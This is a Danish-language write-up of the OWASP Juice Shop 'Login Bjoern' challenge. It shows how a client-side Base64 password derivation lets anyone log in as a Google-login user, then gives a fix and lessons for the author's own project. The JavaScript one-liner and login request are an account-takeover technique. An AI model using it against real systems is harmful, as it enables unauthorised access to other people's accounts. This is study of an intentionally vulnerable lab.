# Login Bjoern (⭐⭐⭐⭐)

**Kategori:** Broken Authentication – A07  
**Dato:** 2026-11-29  
**Miljø:** OWASP Juice Shop i Docker, Chrome DevTools  
**Status:** Løst

## Mål

Logge ind på Bjoerns Gmail-konto uden at ændre hans adgangskode, bruge SQL injection eller hacke hans Google-konto.

## Forventet adgangsregel

Kun Bjoern må kunne logge ind på sin konto. Når login sker via Google, skal serveren selv kontrollere, at Google har bekræftet, hvem brugeren er.

## Fremgangsmåde

1. Jeg fandt Bjoerns e-mailadresse, `bjoern.kimminich@gmail.com`, under administrationssiden.
2. Jeg åbnede Chrome DevTools med `F12` og ledte i JavaScript-koden efter den kode, der håndterer Google-login (OAuth).
3. Jeg fandt en funktion, der laver brugerens adgangskode ud fra e-mailen: E-mailen vendes baglæns og Base64-kodes.
4. Jeg afprøvede funktionen i konsollen med Bjoerns e-mail.
5. Jeg loggede ind på det almindelige login med e-mailen og den udregnede adgangskode.

## Request

Koden i konsollen:

```javascript
window.btoa("bjoern.kimminich@gmail.com".split("").reverse().join(""))
// 'bW9jLmxpYW1nQGhjaW5pbW1pay5ucmVvamI='
```

Det almindelige login med den udregnede adgangskode:

```http
POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"bjoern.kimminich@gmail.com","password":"bW9jLmxpYW1nQGhjaW5pbW1pay5ucmVvamI="}
```

## Resultat og bevis

Jeg kunne logge ind som Bjoern med hans e-mail og den udregnede adgangskode, og Score Board viste opgaven som løst.

## Manglende kontrol

- Google-login bliver afgjort i browseren. Frontenden henter e-mailen hos Google og logger derefter ind på det almindelige login med en adgangskode, den selv udregner. Serveren tjekker aldrig et token fra Google.
- Adgangskoden er lavet ud fra offentlige oplysninger (e-mailen). Den indeholder intet tilfældigt eller hemmeligt.
- Base64 er kodning, ikke kryptering. Når algoritmen står i JavaScript-koden, kan alle udregne adgangskoden.

## Konsekvens

Alle brugere, der har oprettet sig med Google-login, kan overtages af alle, der kender deres e-mail.

## Rettelse

- Serveren skal selv gennemføre OAuth/OpenID Connect og validere Googles ID-token (signatur, `iss`, `aud`, `exp`), før den udsteder sin egen session eller JWT.
- Konti, der kun bruger Google-login, skal ikke have en adgangskode, der kan bruges på det almindelige login.

## Overførsel til miseOS

miseOS har ikke Google-login, men princippet gælder: Serveren skal selv afgøre, hvem brugeren er, ud fra noget den kan verificere.

Det ved jeg fra koden:
- Det er serveren, der udsteder JWT'en efter login (`SecurityService`). Frontenden udregner ikke noget, der bruges til at logge ind.
- `verifyAndExtract` tjekker signaturen med `MACVerifier`, før claims bliver læst. Derefter tjekkes `exp`, `nbf` (hvis den findes) og `iss`, og rollen skal passe til `UserRole`.
- `aud` bliver ikke tjekket. Med én backend er det ikke nødvendigt, men det skal tilføjes, hvis miseOS får flere tjenester.
- Testbrugernes e-mails og adgangskoder lå i `http-client.env.json` i den offentlige git-historik. Det er samme slags fejl som her: en "hemmelighed", som alle kan læse.

Testene står i [testlisten](../../../emner/miseos-testliste.md#tokenvalidering-m074). Se også [A07-noterne](../../../emner/authentication.md#det-tager-jeg-med-fra-juice-shop-til-miseos) og [JWT-noterne](../../../emner/jwt.md#miseos--min-egen-analyse-af-jwt-koden).

## Det jeg lærte

Kode i frontenden kan alle læse, så en "hemmelighed", der udregnes i JavaScript, er ikke hemmelig. Login skal afgøres på serveren. Det er samme mønster som i PortSwiggers 2FA-labs, hvor serveren stolede på noget fra klienten.
